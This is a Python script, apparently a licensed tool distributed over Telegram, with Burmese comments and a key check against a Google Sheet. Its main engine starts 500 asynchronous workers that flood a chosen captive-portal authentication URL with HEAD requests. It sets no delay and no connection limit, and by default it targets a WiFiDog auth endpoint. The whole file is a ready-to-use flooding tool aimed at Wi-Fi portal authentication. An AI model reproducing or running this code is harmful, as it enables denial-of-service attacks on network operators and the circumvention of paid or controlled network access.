#!/usr/bin/env python3
import asyncio
import aiohttp
import requests
import random
import time
import os
import sys
import socket
import csv
import io
from datetime import datetime
from urllib.parse import urlparse

# ===============================
# ကိုယ်ပိုင် BRAND သတ်မှတ်ချက်များ
# ===============================
ADMIN_TELEGRAM = "@mgzan201"
CHANNEL_LINK = "https://t.me/starlinkvpnfile"
# Google Sheet ID
SHEET_ID = "10CzzehE4OF285S66WF4wZcvoygcC0ke7FP2t2pUmreI"
CSV_URL = f"https://docs.google.com/spreadsheets/d/{SHEET_ID}/export?format=csv"

# အရောင်များ
RED = "\033[1;31m"
GREEN = "\033[1;32m"
YELLOW = "\033[1;33m"
CYAN = "\033[1;36m"
WHITE = "\033[0m"

# ===============================
# KEY SYSTEM (EXPIRY CHECK)
# ===============================
def get_system_key():
    """စက်ရဲ့ Unique Key ကို ထုတ်ပေးခြင်း"""
    try: uid = os.getuid()
    except: uid = 1000
    user = os.environ.get('USER', 'user')
    return f"{uid}{user}"

def check_approval():
    """Google Sheet ထဲမှာ Key ရှိမရှိနှင့် ရက်စွဲကုန်မကုန် စစ်ဆေးခြင်း"""
    os.system('clear')
    display_banner()
    my_key = get_system_key()
    print(f"{CYAN}[*] Checking License: {my_key}...{WHITE}")
    
    try:
        # Google Sheet ကို CSV format နဲ့ လှမ်းဖတ်ခြင်း
        response = requests.get(CSV_URL, timeout=10)
        if response.status_code == 200:
            f = io.StringIO(response.text)
            reader = csv.reader(f)
            
            for row in reader:
                if len(row) >= 2:
                    sheet_key = row[0].strip()
                    expiry_str = row[1].strip()
                    
                    if sheet_key == my_key:
                        # ရက်စွဲကို စစ်ဆေးခြင်း
                        try:
                            expiry_date = datetime.strptime(expiry_str, "%Y-%m-%d")
                            if datetime.now() <= expiry_date:
                                print(f"{GREEN}[✓] Access Granted! Valid until: {expiry_str}{WHITE}")
                                time.sleep(1.5)
                                return True
                            else:
                                print(f"{RED}[!] Your Key has expired on {expiry_str}{WHITE}")
                                return False
                        except ValueError:
                            print(f"{RED}[!] Date Format Error in Sheet. Use YYYY-MM-DD{WHITE}")
                            return False
    except Exception as e:
        print(f"{YELLOW}[!] Connection Error. Please check internet.{WHITE}")
        return False
    
    # Key မတွေ့ရှိပါက ပြသမည့် Box
    print(f"{RED}╔══════════════════════════════════════════════╗")
    print(f"║             ❌ KEY NOT APPROVED              ║")
    print(f"╠══════════════════════════════════════════════╣")
    print(f"║  Your Key: {my_key:<31} ║")
    print(f"║  Contact Admin: {ADMIN_TELEGRAM:<26} ║")
    print(f"║  Join Channel: {CHANNEL_LINK:<27} ║")
    print(f"╚══════════════════════════════════════════════╝{WHITE}")
    return False

# ===============================
# UI & BANNER
# ===============================
def display_banner():
    banner = f"""
{RED}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃{GREEN}   __  __  ____   _____             _   _     {RED}┃
┃{GREEN}  |  \/  |/ ___| |__  / __ _ _ __  | | | |    {RED}┃
┃{GREEN}  | |\/| | |  _    / / / _` | '_ \ | | | |    {RED}┃
┃{GREEN}  | |  | | |_| |  / /_| (_| | | | || |_| |    {RED}┃
┃{GREEN}  |_|  |_|\____| /____|\__,_|_| |_| \___/     {RED}┃
┃{CYAN}         >> PREMIUM NETWORK ENGINE <<         {RED}┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{WHITE}
    """
    print(banner)

# ===============================
# HIGH-SPEED CORE ENGINE
# ===============================
class MgZanEngine:
    def __init__(self, target_url):
        self.target_url = target_url
        self.success = 0
        self.fail = 0
        self.is_running = True
        self.threads = 500  # လိုင်းဆွဲအားအတွက် Worker အရေအတွက်

    async def worker(self, session):
        while self.is_running:
            try:
                headers = {
                    "User-Agent": f"Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/{random.randint(100,115)}.0.0.0",
                    "Connection": "keep-alive"
                }
                # Speed မြှင့်ရန် GET အစား HEAD ကို သုံးထားသည်
                async with session.head(self.target_url, headers=headers, timeout=3, ssl=False) as res:
                    if res.status < 400:
                        self.success += 1
                    else:
                        self.fail += 1
            except:
                self.fail += 1
            
            await asyncio.sleep(0) # အရှိန်အမြင့်ဆုံးအတွက် delay မထားပါ

    async def monitor(self):
        start_time = time.time()
        while self.is_running:
            await asyncio.sleep(0.5)
            total = self.success + self.fail
            if total > 0:
                elapsed = time.time() - start_time
                rps = total / elapsed
                sys.stdout.write(f"\r🚀 {CYAN}Speed: {rps:.1f} r/s | {GREEN}Success: {self.success} | {RED}Fail: {self.fail}{WHITE}")
                sys.stdout.flush()

    async def run(self):
        # TCPConnector limit ကို ဖြုတ်ပြီး Speed မြှင့်ခြင်း
        connector = aiohttp.TCPConnector(limit=None, ttl_dns_cache=300, family=socket.AF_INET)
        async with aiohttp.ClientSession(connector=connector) as session:
            print(f"{YELLOW}[*] Spawning {self.threads} high-speed workers...{WHITE}")
            tasks = [asyncio.create_task(self.worker(session)) for _ in range(self.threads)]
            tasks.append(asyncio.create_task(self.monitor()))
            await asyncio.gather(*tasks)

# ===============================
# MAIN START
# ===============================
if __name__ == "__main__":
    if check_approval():
        print(f"\n{YELLOW}[*] Enter Portal Auth URL (or press Enter for default):{WHITE}")
        target = input(f"{CYAN}>> {WHITE}").strip()
        
        if not target:
            target = "http://192.168.60.1:2060/wifidog/auth?token=MGZAN_TEST"
            
        print(f"\n{GREEN}[+] Engine Starting... Pulse active!{WHITE}")
        engine = MgZanEngine(target)
        try:
            asyncio.run(engine.run())
        except KeyboardInterrupt:
            engine.is_running = False
            print(f"\n\n{RED}[!] Tool Stopped by User.{WHITE}")
